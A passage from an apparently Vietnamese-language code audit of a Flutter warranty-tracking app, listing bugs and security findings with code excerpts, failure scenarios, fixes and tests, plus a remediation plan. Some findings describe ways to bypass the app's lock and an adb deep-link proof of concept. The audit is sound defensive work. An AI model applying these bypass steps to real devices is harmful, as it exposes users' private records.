final canSnooze = custom || (end != null && r.dueDate < end && from < end);  // board
```
- Kịch bản lỗi: tab "Sắp tới" cho vuốt hoãn mọi reminder OPEN. Hôm nay 2026-12-07, hạn bảo hành 2027-01-26, mốc 30 ngày có `dueDate` 2026-12-27 → hoãn thành `snoozedUntil` 2026-12-14, bắn sớm hơn 13 ngày. Reminder custom hạn 2027-01-07 → hoãn thành 2026-12-14. Công thức §5.2.8 `min(today+7, end)` ngầm giả định reminder đã bắn.
- Cách sửa: tính mốc hoãn từ `max(today, fireDay)`, hoặc không cho hoãn khi `fireDay > today`. Suspected – cần quyết định: sửa câu chữ §5.2.8 cho rõ.
```dart
final from = max(today, reminder.snoozedUntil ?? reminder.dueDate);
final until = from + snoozeDays; // warranty: min(until, warrantyEnd)
```
- Cách test: unit `snooze` với `dueDate = today + 20` → `snoozedUntil >= dueDate`.
- Effort: S

#### REM-05 — Hai notification cho cùng một đồ trong cùng ngày (hoãn tới ngày cuối + mốc 0 ngày)
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reminders/domain/notification_plan.dart:107-138`, `:177-197`; `lib/features/reminders/domain/reminder_actions.dart:102-106`
```dart
} else {
  byDay.putIfAbsent(d.day, () => []).add(d);
}
```
- Kịch bản lỗi: offsets [30,7,0], hạn 2026-12-20. Mốc 7 ngày bắn 12-13, người dùng bấm "Hoãn tới ngày cuối" → `snoozedUntil` 12-20, trùng mốc 0 ngày. Nếu `syncAll` không chạy ngày 12-20 trước 09:00 → notification nhóm "2 bảo hành" với dòng "Máy giặt: hôm nay" lặp hai lần. Vi phạm §5.2.6 (tối đa một WARRANTY_AUTO đang mở) giữa hai lần sync.
- Cách sửa: trong `planNotifications`, mỗi `(itemId, day)` chỉ giữ một `warrantyAuto` (ưu tiên `dueDate` lớn nhất).
- Cách test: unit `planNotifications` với 2 `warrantyAuto` cùng item cùng ngày → 1 notification không nhóm.
- Effort: S

#### REM-06 — Gateway ở UI isolate giữ timezone, nhãn action, tên channel suốt đời process
- Severity: Low · Category: Bug · Confidence: Confirmed về code; tác động cần kiểm trên máy thật
- Vị trí: `lib/features/reminders/data/local_notification_gateway.dart:35-74`, `:100-104`
```dart
Future<void> _ensureReady() => _ready ??= _init()...
// _init: tz.setLocalLocation(resolveLocalLocation(id, DateTime.now().timeZoneOffset));
Future<String> timeZoneName() async { await _ensureReady(); return tz.local.name; }
```
- Kịch bản lỗi: bay HCM → Tokyo khi process còn sống. Resume → scheduler thấy zone vẫn `Asia/Ho_Chi_Minh` nên không lên lịch lại; lịch mới tạo bằng `TZDateTime(HCM, 9:00)` = 11:00 giờ Tokyo. Job hằng ngày (isolate mới) đọc đúng zone Tokyo và lên lịch lại cả 50; lần resume sau UI đổi ngược về HCM — hai bên đổi qua đổi lại. Đổi ngôn ngữ: nhãn action và tên channel giữ ngôn ngữ cũ tới khi restart.
- Cách sửa: `timeZoneName()` đọc lại `FlutterTimezone.getLocalTimezone()` và `tz.setLocalLocation(...)` mỗi lần; làm mới `_actionLabels`/channel đầu mỗi batch `schedule` (`createNotificationChannel` idempotent).
- Cách test: máy thật: app ở nền, đổi múi giờ, resume, `adb shell dumpsys alarm | grep smart_warranty`.
- Effort: S

#### REM-07 — Reminder có giờ hẹn hôm nay đã qua thì không bao giờ báo
- Severity: Low · Category: Potential Bug · Confidence: Confirmed về hành vi; Suspected – cần quyết định về thiết kế (§5.2/§6.3 không nói rõ)
- Vị trí: `lib/features/reminders/domain/notification_plan.dart:97-98`; `lib/features/reminders/domain/custom_reminder.dart:33-34`; `lib/features/reminders/domain/reminder_planner.dart:52`
```dart
if (fireAt.isAfter(now)) due.add(...);
if (dueDay != null && isNew && dueDay < today) CustomReminderError.dateInPast,
```
- Kịch bản lỗi: 15:00 tạo reminder tùy chỉnh "hôm nay" giờ mặc định 09:00 → validation cho qua, thẻ ở nhóm "Hôm nay" nhưng không có notification. 10:00 thêm đồ còn đúng 7 ngày bảo hành → mốc 7 ngày (hôm nay 09:00) bị bỏ. 08:30 đổi giờ nhắc 09:00 → 08:00 → các mốc hôm nay mất.
- Cách sửa: (a) form chặn ngày + giờ ở quá khứ cho reminder mới, hoặc (b) planner lên lịch `now + 1 phút` cho reminder OPEN có `fireAt` hôm nay đã qua mà chưa từng báo (dùng `lastNotifiedOn` — cột có trong schema §4.3 nhưng chưa được ghi ở đâu).
- Cách test: unit `planNotifications` với `now` = 10:00, reminder hôm nay 09:00 → kỳ vọng theo quyết định.
- Effort: S/M

#### REM-08 — Lưu reminder tùy chỉnh: lỗi DB để form kẹt ở trạng thái "đang lưu"
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reminders/presentation/reminder_form_page.dart:162-185`
```dart
setState(() => _saving = true);
...
final saved = await ref.read(reminderControllerProvider).saveCustom(...);
```
- Kịch bản lỗi: `_store.save` ném lỗi (`SQLITE_BUSY` sau 5 s khi isolate nền đang ghi, hoặc đầy bộ nhớ) → không có `try`, `_saving` kẹt true, nút Lưu khóa, không báo lỗi; exception rơi vào `PlatformDispatcher.onError`.
- Cách sửa: `try/catch`, khi lỗi hiện `l.errGeneric` và `setState(() => _saving = false)` nếu `mounted`.
- Cách test: widget test với store fake ném lỗi khi `save` → snackbar lỗi, nút Lưu bật lại.
- Effort: S

**Điểm tốt đã xác nhận (module 3.4):** ngày lưu dạng epochDay từ giờ local, không lệch UTC; `plusMonths` cắt về cuối tháng đúng (31/1 + 1 tháng, 29/2); hạn tính cả ngày cuối, đúng §5.1; `stableNotificationId` FNV-1a 31 bit luôn dương; rolling window 50 gom cả các reminder cùng ngày với cái thứ 50, fingerprint gồm zone + nội dung; `run()` xếp hàng tuần tự, lỗi ghi `last_scheduler_error`; mọi đường ghi item/CSV/restore đều sync + reschedule; dùng `inexactAllowWhileIdle` nên không cần quyền exact alarm; receiver boot `exported=false`; payload notification validate UUID, item phải còn sống, lỗi thì về Home, giữ lại khi đang khóa; action handler đọc lại DB và so `itemId`, bấm hai lần không tạo trùng; isolate nền dùng `openDatabaseInBackground`, không tạo DEK mới khi DB đã có; POST_NOTIFICATIONS bị chặn có banner dẫn vào Settings; ẩn tên đồ trong notification khi bật App Lock; `TodayController` tự sang ngày lúc nửa đêm và hủy Timer.

### 3.5 Module: Lock, Paywall, Entitlements, Legal, Support directory

#### LOCK-01 — App Lock không tự khóa nếu rời app giữa lúc xác nhận "Tắt App Lock"
- Severity: Medium · Category: Security · Confidence: Confirmed (nhánh PIN); nhánh prompt sinh trắc học suy từ code `androidx.biometric`, cần kiểm trên máy thật.
- Vị trí: `lib/features/lock/application/lock_controller.dart:67-78`, `:98-108`; gọi từ `lib/features/lock/presentation/security_section.dart:101-108`
```dart
Future<AuthResult> confirm(String reason) async {
  if (_authenticating) return AuthResult.failed;
  _authenticating = true;
  try { return await ref.read(authGatewayProvider).authenticate(reason); }
  finally { _authenticating = false; _pausedAt = null; ... }
}
void onLifecycle(AppLifecycleState next) {
  if (!state.enabled || _authenticating) return;   // paused bị bỏ qua
  ...
  case AppLifecycleState.paused:
    _pausedAt = ref.read(clockProvider)();
    if (state.timeoutSec == 0) state = state.copyWith(locked: true);
```
- Kịch bản lỗi: App Lock bật, app đang mở. Chủ máy gạt tắt App Lock → `confirm` hiện prompt → chọn "Dùng PIN" → bấm Home, bỏ máy (đang mở khóa). `paused` bị bỏ qua vì `_authenticating == true`. Một giờ sau người khác mở từ Recents, bấm Back trên màn PIN → `failed`, `finally` đặt `_pausedAt = null` → `resumed` thấy `away == null` → không khóa, xem toàn bộ dữ liệu (kể cả timeout "Ngay lập tức").
- Đã kiểm tra nơi khác: `confirm` chỉ gọi từ `_enable` (lock đang tắt, vô hại) và `_disable` (bị lỗi). `LockGate`, `bootstrap` không kiểm thời gian.
- Cách sửa: vẫn ghi `_pausedAt` khi đang xác thực; chỉ xóa khi auth thành công.
```dart
case AppLifecycleState.paused:
  if (state.locked) return;
  _pausedAt ??= ref.read(clockProvider)();
  if (state.timeoutSec == 0 && !_authenticating) state = state.copyWith(locked: true);
// confirm(): final r = await ...; if (r == AuthResult.ok) _pausedAt = null; return r;
```
- Cách test: unit test `LockController` với `AuthGateway` giả dùng `Completer`: `confirm` → `paused` → clock +120 s → auth `failed` → `resumed` → assert `locked == true`; ca auth `ok` → không khóa.
- Effort: S

#### LOCK-02 — Timeout khóa dùng đồng hồ tường, lùi giờ hệ thống thì không khóa
- Severity: Low · Category: Security · Confidence: Confirmed
- Vị trí: `lib/features/lock/application/lock_controller.dart:107`, `:110-119`; `clockProvider` = `DateTime.now` (`lib/bootstrap.dart:127`)
```dart
final away = at == null ? null : ref.read(clockProvider)().difference(at);
locked: state.locked || (away != null && away.inSeconds >= state.timeoutSec),
```
- Kịch bản lỗi: app ở nền 30 phút, timeout 5 phút. Người cầm máy đang mở khóa lùi đồng hồ 30 phút → `away` ≈ 0 hoặc âm → không khóa. NTP chỉnh lùi cũng bỏ lỡ một lần khóa.
- Đã kiểm tra nơi khác: `EntitlementService` có chặn đồng hồ lùi; lock thì không.
- Cách sửa: dùng đồng hồ đơn điệu (`Stopwatch`) hoặc khóa khi `away.isNegative`.
```dart
final _away = Stopwatch();            // paused: _away..reset()..start()
final elapsed = _away.isRunning ? _away.elapsed : null;   // resumed
```
- Cách test: unit test clock lùi giữa `paused` và `resumed` → phải khóa.
- Effort: S

#### LOCK-03 — Nút Back khi đang khóa điều khiển navigator bị ẩn phía sau
- Severity: Low · Category: Bug · Confidence: Confirmed (theo logic framework; nên chốt bằng widget test)
- Vị trí: `lib/features/lock/presentation/lock_gate.dart:55-65`, `lib/features/lock/presentation/lock_screen.dart:66-135`
```dart
Stack(children: [
  Offstage(offstage: locked, child: ExcludeSemantics(excluding: covered, child: widget.child)),
  if (locked) const LockScreen(),   // không phải route, không chặn back
```
- Kịch bản lỗi: Back hệ thống vẫn tới GoRouter khi đang khóa. Ở `ItemFormPage` hộp "Bỏ thay đổi?" bật lên không ai thấy; ở wizard lùi bước; ở shell đổi tab. Mở khóa xong người dùng thấy màn khác/dialog lạ. Không lộ dữ liệu.
- Cách sửa:
```dart
if (locked) BackButtonListener(
  onBackButtonPressed: () async { SystemNavigator.pop(); return true; },
  child: const LockScreen()),
```
- Cách test: widget test bật lock, push `/item/x`, `tester.binding.handlePopRoute()`, assert location vẫn `/item/x`.
- Effort: S

#### LOCK-04 — Activity exported + Flutter deep linking mặc định bật: app khác điều hướng được tới mọi route
- Severity: Low · Category: Security · Confidence: Confirmed về đường đi trong code (`FlutterActivityLaunchConfigs.deepLinkEnabled` mặc định `true`, router không đặt `overridePlatformDefaultLocation`); cần chạy adb để chốt.
- Vị trí: `android/app/src/main/AndroidManifest.xml:31-52` (thiếu `flutter_deeplinking_enabled`), `lib/app/router.dart:60-73`
```xml
<activity android:name=".MainActivity" android:exported="true" android:launchMode="singleTop" ...>
  <!-- không có <meta-data android:name="flutter_deeplinking_enabled" android:value="false"/> -->
```
- Kịch bản lỗi: app bất kỳ gửi explicit intent có data tới `MainActivity` → GoRouter `go(...)` tới `/restore`, `/item/<id>/edit`, `/settings/diagnostics`... `go` thay cả stack, bỏ qua `PopScope` → form đang sửa dở bị đóng. Trái §13 "chỉ scheme nội bộ; validate ID". Khi đang khóa `LockGate` vẫn che → không vượt khóa.
- Cách sửa: tắt vì app không dùng deep link Flutter.
```xml
<meta-data android:name="flutter_deeplinking_enabled" android:value="false"/>
```
- Cách test: `adb shell am start -n com.xocami.smart_warranty.dev/com.xocami.smart_warranty.MainActivity -d "x://h/settings/csv-import"` trước/sau khi sửa.
- Effort: S

#### SUP-01 — Lỗi ghi cache support directory làm mất bản cũ và hiện "offline" dù đã tải + verify xong
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/support_directory/application/support_loader.dart:56-82`, `lib/features/support_directory/data/file_support_cache.dart:32-50`
```dart
await cache.write(country, SupportCacheEntry(...));   // loader: không try/catch
return SupportReady(directory, now);
// cache.write: xóa .meta trước rồi mới ghi .json/.sig
await File('$base.meta').delete();
await _replace('$base.json', entry.bytes);
```
- Kịch bản lỗi: đầy bộ nhớ/lỗi IO khi `_replace` → `.meta` đã xóa nên cache cũ mất; exception thoát `load` → UI "offline" dù dữ liệu mới hợp lệ; lần sau mất mốc chống rollback (`version >=` chỉ so khi có cache). Trái §6.10 "Tải lỗi thì giữ bản cũ".
- Cách sửa: try/catch quanh `cache.write` trong loader, vẫn trả `SupportReady`; ở cache chỉ xóa `.meta` sau khi đã ghi xong `.json.tmp`/`.sig.tmp`.
- Cách test: `SupportCache` giả ném lỗi ở `write` → assert `load` trả `SupportReady` (nhánh `Fetched` và `NotModified`).
- Effort: S

#### PAY-01 — `productAlreadyPurchasedError` bị báo "Mua thất bại"
- Severity: Low · Category: Potential Bug · Confidence: Suspected (cần kiểm purchases-android 9.x có tự sync quyền khi Play trả `ITEM_ALREADY_OWNED`)
- Vị trí: `lib/core/entitlements/revenuecat_gateway.dart:58-63`, `lib/features/paywall/presentation/paywall_page.dart:58-59`
```dart
return switch (PurchasesErrorHelper.getErrorCode(e)) {
  PurchasesErrorCode.purchaseCancelledError => const PurchaseCancelled(),
  PurchasesErrorCode.paymentPendingError => const PurchasePending(),
  _ => const PurchaseFailed(),
};
```
- Kịch bản lỗi: người đã mua Lifetime cài lại trên máy khác, cache trống, bấm Mua → Play trả "đã sở hữu" → app báo thất bại, vẫn Free; người dùng không biết phải bấm Restore.
- Cách sửa: map `productAlreadyPurchasedError` sang gọi `restore()` hoặc outcome riêng để paywall gợi ý Restore.
- Cách test: unit test `EntitlementService.purchase` với gateway giả ném mã này → assert Premium/restore.
- Effort: S

#### PAY-02 — Grace 3 ngày (ADR-11) gần như vô hiệu khi SDK phát CustomerInfo cache cũ lúc offline
- Severity: Low · Category: Potential Bug · Confidence: Suspected – cần quyết định (cần kiểm `getCustomerInfo()`/listener có phát CustomerInfo cache khi offline không)
- Vị trí: `lib/core/entitlements/revenuecat_gateway.dart:17-27`, `lib/core/entitlements/entitlement_service.dart:74-78`, `:140-148`
```dart
Purchases.getCustomerInfo().then((info) => _live.add(_snapshot(info)), ...);
Future<void> _apply(PremiumSnapshot live) async { _hasLive = true; _set(live.isPremium ? ... ); await _cache.write(live); }
```
- Kịch bản lỗi: gói tháng gia hạn phía server khi user offline > 3 ngày; SDK phát CustomerInfo cache (đã hết hạn theo giờ máy) → `_apply` coi là live, hạ Free và ghi đè cache → grace `expiresAt + 3 ngày` không còn tác dụng.
- Cách sửa: chỉ coi là live/ghi đè cache khi CustomerInfo mới (so `requestDate`); snapshot Free với `requestDate` cũ thì vẫn áp `_fromCache`.
- Cách test: thủ công trên máy offline với gói test đã qua kỳ gia hạn; unit test gateway giả phát Free khi cache `expiresAt` cách 1 ngày.
- Effort: M

**Điểm tốt đã xác nhận (module 3.5):** cold start luôn khóa khi bật lock; `LocalAuthGateway` fail-closed; `FLAG_SECURE` đặt trước `runApp` + lớp che khi `inactive`; link notification bị giữ tới khi mở khóa; Markdown legal tự render, không HTML/ảnh, chỉ `https`/`mailto`; tên tài liệu legal là enum, không path traversal; fetch legal/support có timeout 10 s, giới hạn kích thước (512 KB / 1 MB), ghi tmp + rename; support directory verify Ed25519 trên bytes thô ở mọi lần đọc, chống rollback version (trừ lần cài mới); validate từng trường support (`https`, regex phone/email); paywall chống double-tap (`_busy`, `PopScope`), check `mounted`; entitlement cache chống lùi đồng hồ.

### 3.6 Module: App shell, Settings, Reports, Onboarding, Household, Taxonomy

#### RPT-01 — PDF bảo hiểm hiện ô vuông cho tên đồ và ký hiệu tiền ngoài Latin
- Severity: High · Category: Bug · Confidence: Confirmed (tự kiểm cmap `assets/fonts/BeVietnamPro-Regular.ttf` bằng fontTools: thiếu U+51B7 冷, U+3042 あ, U+0416 Ж, U+0627 ا, U+20A9 ₩, U+20B9 ₹, U+20BD ₽, U+0E3F ฿, U+20BA ₺; có € và ₫; grep `lib` không có `fontFallback`/Noto)
- Vị trí: `lib/features/reports/data/report_assembler.dart:88-92`; `lib/features/reports/providers.dart:30-42`; `lib/app/locale_resolver.dart:91-98`
```dart
final theme = pw.ThemeData.withFont(
  base: pw.Font.ttf(ByteData.sublistView(fonts.regular)),
  bold: pw.Font.ttf(ByteData.sublistView(fonts.bold)),
);
```
- Kịch bản lỗi: PDF chỉ nhúng BeVietnamPro, không có `fontFallback`. `pdfLocale` chỉ đổi **nhãn** sang tiếng Anh; dữ liệu người dùng (tên đồ, brand/model, tên chủ, giá) vẫn đi thẳng vào PDF, glyph thiếu được vẽ thành placeholder (`pdf` 3.13.1 `text.dart:903-913`). User ja/zh/ko/ru/ar/hi/th đặt tên đồ bằng chữ của họ → cả cột "Item" thành ô vuông. Giá KRW/INR/RUB/THB/TRY hiện ô vuông kể cả khi PDF ở locale en. Đây là tài liệu nộp bảo hiểm (Pro), hỏng với 8/20 locale.
- Cách sửa: thêm `fontFallback` (ít nhất Noto Sans cho ký hiệu tiền, Noto CJK/Thai/Arabic/Devanagari tải theo locale hoặc theo script có trong dữ liệu): `pw.ThemeData.withFont(base: ..., fontFallback: [notoSymbols, notoCjk])`. Nếu không muốn tăng dung lượng app: tối thiểu format giá bằng mã ISO (`NumberFormat.currency(name: c, symbol: c)`) khi font thiếu ký hiệu.
- Cách test: unit test `ReportAssembler` với tên '冷蔵庫' và giá KRW; kiểm mọi rune trong text có trong cmap của các font đã nhúng, hoặc rasterize và so golden.
- Effort: M

#### RPT-02 — Reports giữ nguyên "hôm nay" từ lúc mở tab: số còn bảo hành và timeline 12 tháng lệch ngày
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reports/providers.dart:19-23`; `lib/features/reports/data/drift_report_repository.dart:15-18`
```dart
final reportProvider = StreamProvider.autoDispose<ReportSnapshot>(
  (ref) => ref.watch(reportRepositoryProvider)
      .watch(today: ref.watch(clockProvider)()),
);
// repo: .watch().asyncMap((_) => _load(today));
```
- Kịch bản lỗi: `clockProvider` không bao giờ đổi nên `today` bị bắt một lần; `ReportsPage` nằm trong `StatefulShellRoute.indexedStack` nên provider không bị dispose. App sống qua đêm/qua tháng → "Còn bảo hành", đỉnh timeline, tháng đầu biểu đồ vẫn theo ngày cũ (kể cả khi stream chạy lại). Home dùng `todayProvider` nên hai màn lệch số.
- Cách sửa: `.watch(today: ref.watch(todayProvider))`.
- Cách test: override `clockProvider` bằng đồng hồ giả, mở Reports, tăng ngày + gửi lifecycle resumed → `activeCount` và `months.first` đổi.
- Effort: S

#### RPT-03 — PDF/CSV đã chia sẻ còn nằm trong `cache/share_plus`, không bị dọn kể cả sau "Xóa toàn bộ dữ liệu"
- Severity: Medium · Category: Security · Confidence: Confirmed (cùng gốc với ATT-01, sửa chung)
- Vị trí: `lib/features/reports/application/report_export_controller.dart:307-322`; `lib/core/files/temp_dirs.dart:23`; `lib/features/settings/application/data_wiper.dart:46-48`
```dart
await ref.read(fileSharerProvider)(file, name: ..., mimeType: 'application/pdf');
} finally { if (await file.exists()) await file.delete(); }
```
- Kịch bản lỗi: `share_plus` 13.3.1 (`Share.kt:239`, `copyToShareCacheFolder`) chép file vào `cacheDir/share_plus/`, chỉ xóa ở lần share sau. App chỉ xóa bản gốc trong `exports/`; bản chép (tên chủ, giá, ảnh hóa đơn, serial không che nếu tắt mask) nằm lại vô thời hạn. `TempDirs.cleanStale` và `DataWiper` không biết thư mục này, trong khi hộp thoại wipe nói mọi tài liệu sẽ bị xóa. Cache riêng của app, app khác không đọc được → Medium.
- Cách sửa: thêm `Directory(p.join(tmp.path, 'share_plus'))` vào `TempDirs.all` (`cleanStale` 1 h vẫn để yên share đang diễn ra; DataWiper tự xóa được).
- Cách test: unit test `TempDirs(tmp).all` chứa `share_plus`; test `DataWiper` tạo file trong `tmp/share_plus` → bị xóa.
- Effort: S

#### SET-01 — Wipe thất bại một phần để app chạy trên DB đã đóng/đã xóa, và vẫn bấm Cancel được
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/settings/presentation/danger_zone.dart:60-79`, `:128-130`; `lib/features/settings/providers.dart:80`
```dart
final ok = await ref.read(dataWiperProvider)();
if (!mounted) return;
if (ok) { ...restart... return; }
setState(() { _running = false; _failed = true; });
// actions: TextButton(onPressed: _running ? null : () => Navigator.pop(context))
```
- Kịch bản lỗi: `DataWiper` luôn `closeDb()`, xóa `db.sqlite*` và key trước, rồi trả false nếu **bất kỳ** bước nào lỗi (vd. `cancelNotifications`/`cancelByUniqueName` ném lỗi plugin). Dialog hiện "Thử lại" và cho Cancel → quay về app với `AppDatabase` đã close, file DB và DEK đã mất → mọi stream/lệnh ghi ném lỗi, dữ liệu nhập thêm mất.
- Cách sửa: khi `!ok` và DB đã đóng thì không cho quay lại app: ẩn Cancel, chỉ còn "Thử lại"/"Khởi động lại" (`appRestarterProvider`); hoặc `DataWiper` trả trạng thái từng bước và luôn restart khi `dbGone || keyGone`.
- Cách test: widget test với `cancelNotifications: () async => throw Exception()` → không có Cancel hoặc Cancel gọi restarter.
- Effort: S

#### RPT-04 — Thẻ "Tổng giá trị" sắp xếp theo minor thô giữa các tiền tệ, không theo tiền tệ chính
- Severity: Medium · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reports/data/drift_report_repository.dart:32-43`; `lib/features/reports/presentation/reports_page.dart:139-146`; `lib/features/reports/application/insurance_report_builder.dart:168-169`
```dart
..groupBy([i.currency])
..orderBy([OrderingTerm.desc(sum)]))
...
for (final (i, t) in report.totals.indexed)
  _OneLine(Text(formatPrice(...), style: (i == 0 ? text.displaySmall : text.headlineSmall)
```
- Kịch bản lỗi: tiền tệ chính USD, có $3.000 (300.000 minor) và một món 10.000.000 ₫ (≈ $400). Số to là "10.000.000 ₫", USD bị đẩy xuống dòng nhỏ. Home (`orderCurrencyTotals`) và breakdown đặt tiền tệ chính lên đầu, đúng UI_UX_DESIGN; thẻ này và `_summaryLines` của PDF thì không.
- Cách sửa: `orderCurrencyTotals(totals, ref.watch(primaryCurrencyProvider))` ở UI (hoặc truyền primary vào repo); tương tự cho PDF summary.
- Cách test: repo test USD + VND như trên, primary = USD → `totals.first.currency == 'USD'`.
- Effort: S

#### SET-02 — ComfortPreview phóng chữ hai lần khi Comfort View đang bật
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/settings/presentation/comfort_preview.dart:18-30`; `lib/app/app.dart:47-52`
```dart
final media = MediaQuery.of(context); // đã là comfortTextScaler từ app.dart
data: comfort ? media.copyWith(textScaler: comfortTextScaler(media.textScaler)) : media,
```
- Kịch bản lỗi: Comfort bật → `app.dart` đã scale 1.3, preview nhân thêm → 1.69; preview ở Settings và Quick Setup to hơn thực tế.
- Cách sửa: chỉ áp scaler khi theme ngoài chưa bật comfort (`comfort && !isComfort(context)`); khi `!comfort && isComfort(context)` dùng scaler hệ thống gốc.
- Cách test: widget test bật comfort, đo `MediaQuery.textScalerOf` bên trong `ItemCard` của preview → `scale(1) == 1.3`.
- Effort: S

#### RPT-05 — Breakdown Reports không cập nhật khi đổi tên phòng/danh mục
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/reports/data/drift_report_repository.dart:15-18`; `lib/features/taxonomy/data/drift_classifier_repository.dart:117-135`
```dart
_db.customSelect('SELECT 1', readsFrom: {_db.items}).watch()
// rename: customUpdate(..., updates: {_info})   // chỉ rooms/categories
```
- Kịch bản lỗi: `_groups` join `rooms`/`categories` nhưng stream chỉ nghe `items` → đổi tên "Phòng khách" thì Reports hiện tên cũ tới khi có item thay đổi.
- Cách sửa: `readsFrom: {_db.items, _db.rooms, _db.categories}`.
- Cách test: repo test listen stream, rename room → emit mới có tên mới.
- Effort: S

#### APP-01 — Locale "theo thiết bị" chỉ xét ngôn ngữ ưu tiên đầu tiên
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/app/app.dart:62-66`; `lib/app/locale_resolver.dart:69-89`
```dart
localeListResolutionCallback: (locales, supported) => resolveLocale(
  choice, locales?.firstOrNull ?? const Locale('en'), supported: supported),
```
- Kịch bản lỗi: thiết bị ưu tiên [ca-ES, es-ES] hoặc [uk, ru] → ngôn ngữ đầu không hỗ trợ → app ra tiếng Anh thay vì es/ru.
- Cách sửa: lặp `locales`, trả kết quả khớp đầu tiên (giữ logic zh Hant), chỉ fallback `en` khi không có cái nào.
- Cách test: unit test `[Locale('ca'), Locale('es')]` → `es`.
- Effort: S

#### SET-03 — Diagnostics định dạng ngày theo en_US bất kể ngôn ngữ app
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/settings/presentation/diagnostics_page.dart:44`
```dart
: '${error.type} · ${DateFormat.yMd().add_Hm().format(error.at)}',
```
- Kịch bản lỗi: không nơi nào đặt `Intl.defaultLocale` → user vi thấy "12/7/2026" kiểu M/d.
- Cách sửa: `DateFormat.yMd(Localizations.localeOf(context).toString()).add_Hm()`.
- Cách test: widget test locale vi → dd/MM.
- Effort: S

#### HH-01 — Hộp xóa thành viên đếm cả item trong Thùng rác
- Severity: Low · Category: Bug · Confidence: Confirmed
- Vị trí: `lib/features/household/data/drift_member_repository.dart:74-80`
```dart
..where(_db.items.responsibleMemberId.equals(id));
```
- Kịch bản lỗi: thiếu `deletedAt.isNull()` → thành viên có 1 đồ đang dùng + 2 đồ trong Recently Deleted → hộp thoại báo "3 đồ". Danh mục/phòng thì lọc `deleted_at IS NULL` (`drift_classifier_repository.dart:144-145`).
- Cách sửa: `..where(_db.items.responsibleMemberId.equals(id) & _db.items.deletedAt.isNull())`.
- Cách test: repo test 1 item sống + 1 item xóa mềm → 1.
- Effort: S

#### SET-04 — Khi DB mở lỗi, Settings vẫn cho ghi Danh mục/Phòng/Thành viên vào DB tạm in-memory
- Severity: Low · Category: Potential Bug · Confidence: Suspected (cần kiểm: khi `openFailure` do keystore lỗi thì app dùng DB thật hay in-memory)
- Vị trí: `lib/features/settings/presentation/settings_page.dart:233-247`
```dart
SettingsRow(icon: AppIcons.squaresFour, title: l.categoriesAndRooms,
  onTap: () => context.push('/settings/categories-rooms')),
SettingsRow(icon: AppIcons.usersThree, title: l.householdTitle, ...
```
- Kịch bản lỗi: comment dòng 196 nói các mục này "would read or fill a stand-in". Backup/Restore/CSV import bị khóa nhưng Danh mục/Phòng, Household, Recently deleted thì không → user tạo phòng/thành viên lúc lỗi, restart thì mất mà không cảnh báo.
- Cách sửa: `enabled: !openFailed, subtitle: unavailable` cho các hàng ghi dữ liệu.
- Cách test: widget test override `openFailureProvider` → các hàng bị disable.
- Effort: S

**Điểm tốt đã xác nhận (module 3.6):** `routerProvider` dùng `ref.listen` + `refreshListenable`, GoRouter không bị tạo lại khi settings/locale đổi; `BlockReason.fromCode` và `/legal/:doc` có fallback an toàn; `/design-gallery` loại ở compile-time bằng `const Env.isDevFlavor`; Diagnostics/`last_app_error` chỉ lưu `runtimeType` + thời điểm, không message/stack; PDF dựng trong isolate riêng, ảnh thu về 512 px, ghi `.part` rồi rename, kiểm dung lượng trống, hủy được, mặc định che serial; file export xóa sau khi share; DataWiper xóa cả WAL/snapshot, hộp xác nhận chuẩn hóa full-width/dấu/zero-width; KeyReset idempotent; trùng tên Danh mục/Phòng/Thành viên chặn ở hai lớp (Unicode lowercase + unique index `NOCASE`); dialog dùng `_busy`, check `mounted`, dispose đầy đủ.

## 4. Kế hoạch khắc phục theo giai đoạn

### Giai đoạn 0 — Hotfix trước bản phát hành kế tiếp (≈ 1 ngày)
| Việc | Phụ thuộc | Rủi ro regression |
|---|---|---|
| CORE-01: thêm `res/raw/keep.xml` giữ `@drawable/ic_stat_shield`; thêm bước CI kiểm resource còn trong APK release | Không | Thấp. Bắt buộc kiểm trên **bản release đã shrink**, không kiểm trên debug. |
| CORE-02: hằng `dekStorage` với `AndroidOptions(resetOnError: false)` thay cho 4 chỗ `const FlutterSecureStorage()` | Không | Trung bình: phải xác nhận DEK cũ vẫn đọc được sau nâng cấp (test cài bản cũ → nâng lên). Sau đó lỗi Keystore sẽ hiện `openFailure` thay vì âm thầm mất khóa: kiểm tra màn Home cho trường hợp này. |

### Giai đoạn 1 — Bảo mật & toàn vẹn dữ liệu (≈ 3–5 ngày)
| Việc | Phụ thuộc | Rủi ro regression |
|---|---|---|
| ATT-01 + RPT-03 + temp CSV/backup: thêm `share_plus`, `file_picker` vào `TempDirs`; xóa file nguồn của picker sau khi đọc; `FilePicker.clearTemporaryFiles()` sau CSV import/restore; cân nhắc `pickImage(maxWidth/maxHeight)` (giải quyết luôn ATT-07) | Không | Không xóa thư mục `share_plus` khi share đang diễn ra: giữ quy tắc >1 giờ ở `cleanStale`, chỉ dọn sạch lúc khởi động. Kiểm lại luồng khôi phục ảnh camera (`retrieveLostData`). |
| Đợt "validate restore": BAK-02 (validate row bằng `validateItem` + parse an toàn trong `_build`), BAK-01 (UUID ở biên + `isWithin` trong `AttachmentStore`), BAK-03 (trần `ArchiveFile.size`), BAK-07, BAK-06, CSV-02 | BAK-01 và BAK-02 nên chung một PR vì cùng chỗ `_plan`/`_inspect` | Backup hợp lệ cũ phải vẫn restore được: chạy lại toàn bộ test backup + một bộ backup thật từ các schema cũ. `_build` lenient hơn không được che lỗi dữ liệu thật — nên ghi số row bị bỏ qua lên UI. |
| ATT-05 + CSV-05 + RPT (SUM): trần giá, `parseMinor` trả null khi không hữu hạn | **Cần quyết định mức trần** (đề xuất 10^15 minor) | Dữ liệu đã lưu vượt trần: dùng `TOTAL()` hoặc bắt lỗi ở truy vấn tổng để không làm hỏng Home/Reports. |
